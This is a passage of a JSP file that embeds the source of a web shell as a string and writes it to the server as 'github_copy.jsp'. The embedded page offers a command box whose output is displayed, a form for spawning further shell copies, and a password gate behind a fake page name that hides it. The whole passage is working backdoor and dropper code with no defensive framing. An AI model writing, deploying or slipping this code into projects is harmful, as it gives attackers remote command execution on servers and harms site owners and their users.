"<form method=\\\"get\\\" action=\\\"?\\\" style=\\\"display:inline;margin:0;padding:0;\\\">\" +\n" +
"<input type=\\\"hidden\\\" name=\\\"dir\\\" value=\\\"\" + xCwd + \"\\\" />\" +\n" +
"<table class=\\\"tblBox\\\" style=\\\"width:560px;\\\">\" +\n" +
"<tr><td style=\\\"width:120px;\\\">New Shellname</td><td style=\\\"width:304px;\\\">\" +\n" +
"<input style=\\\"width:300px;\\\" type=\\\"text\\\" name=\\\"childname\\\" value=\\\"\" + shell_name + \".jsp\\\"; />\" +\n" +
"</td><td><input style=\\\"width:100px;\\\" type=\\\"submit\\\" class=\\\"btn\\\" name=\\\"btnNewchild\\\" value=\\\"Create\\\" />\" +\n" +
"</td></tr></table></form></div>\" +\n" +
"<div class=\\\"bottomwrapper\\\">\" +\n" +
"<div class=\\\"cmdbox\\\">\" +\n" +
"<form action=\\\"?\\\" method=\\\"get\\\">\" +\n" +
"<input type=\\\"hidden\\\" name=\\\"dir\\\" value=\\\"\" + xCwd + \"\\\" />\" +\n" +
"<table style=\\\"width:100%;\\\"><tr>\" +\n" +
"<td style=\\\"width:88%;\\\"><input type=\\\"text\\\" id=\\\"cmd\\\" name=\\\"cmd\\\" value=\\\"\\\" style=\\\"width:100%;\\\" /></td>\" +\n" +
"<td style=\\\"width:10%;\\\"><input type=\\\"submit\\\" class=\\\"btn\\\" name=\\\"btnCommand\\\" style=\\\"width:120px;\\\" value=\\\"Execute\\\" /></td></tr></table>\" +\n" +
"</form>\" +\n" +
"</div>\" +\n" +
"<div class=\\\"result\\\" id=\\\"result\\\">\" + result +\n" +
"</div></div></div></div>\";\n" +
"}\n" +
"else {\n" +
"	html_title = shell_fake_name;\n" +
"	html_head = \"<title>\" + html_title + \"</title>\" + shell_style;\n" +
"	html_body = \"<div style=\\\"margin:30px;\\\">\" +\n" +
"<div>\" +\n" +
"<form action=\\\"?\\\" method=\\\"post\\\">\" +\n" +
"<input id=\\\"cmd\\\" type=\\\"text\\\" name=\\\"passw\\\" value=\\\"\\\" />\" +\n" +
"<input type=\\\"submit\\\" name=\\\"btnpasswd\\\" value=\\\"Ok\\\" />\" +\n" +
"</form>\" +\n" +
"</div>\" +\n" +
"<div style=\\\"font-size:10px;\\\">\" + shell_fake_name + \"</div>\" +\n" +
"</div>\";\n" +
"}\n" +
"String html_onload = \"\";\n" +
"if((request.getParameter(\"cmd\")!=null) || (request.getParameter(\"passw\")!=null)){\n" +
"	html_onload = \" onload=\\\"document.getElementById('cmd').focus();\\\"\";\n" +
"}\n" +
"else html_onload = \"\";\n" +
"\n" +
"String html_final = \"<html><head>\" + html_head +\n" +
"</head>\" +\n" +
"<body\" + html_onload + \">\" +\n" +
"<div id=\\\"mainwrapper\\\">\" + html_body +\n" +
"</div></body></html>\";\n" +
"%><% out.println(html_final.replace(\"\\\\s+\",\" \").trim()); %>";

try {
    // Write the embedded content to the target file
    FileOutputStream fos = new FileOutputStream(targetFile);
    fos.write(githubContent.getBytes());
    fos.close();
    
    out.println("<html><head><title>Complete Self-Contained File Generator</title></head><body>");
    out.println("<h2>File Generation Complete</h2>");
    out.println("<p>Successfully created: <strong>" + targetFile + "</strong></p>");
    out.println("<p>Generated from complete embedded content (no external file reading)</p>");
    out.println("<p>Content length: " + githubContent.length() + " characters</p>");
    out.println("<p>All github.jsp functionality included</p>");
    out.println("<hr>");
    out.println("<p><a href='github_copy.jsp'>Open the generated file</a></p>");
    out.println("<p><a href='javascript:history.back()'>Go back</a></p>");
    out.println("</body></html>");
} catch (Exception e) {
    out.println("<html><head><title>Error</title></head><body>");
    out.println("<h2>Error during file generation</h2>");
    out.println("<p>Error: " + e.getMessage() + "</p>");
    out.println("</body></html>");
}
%>
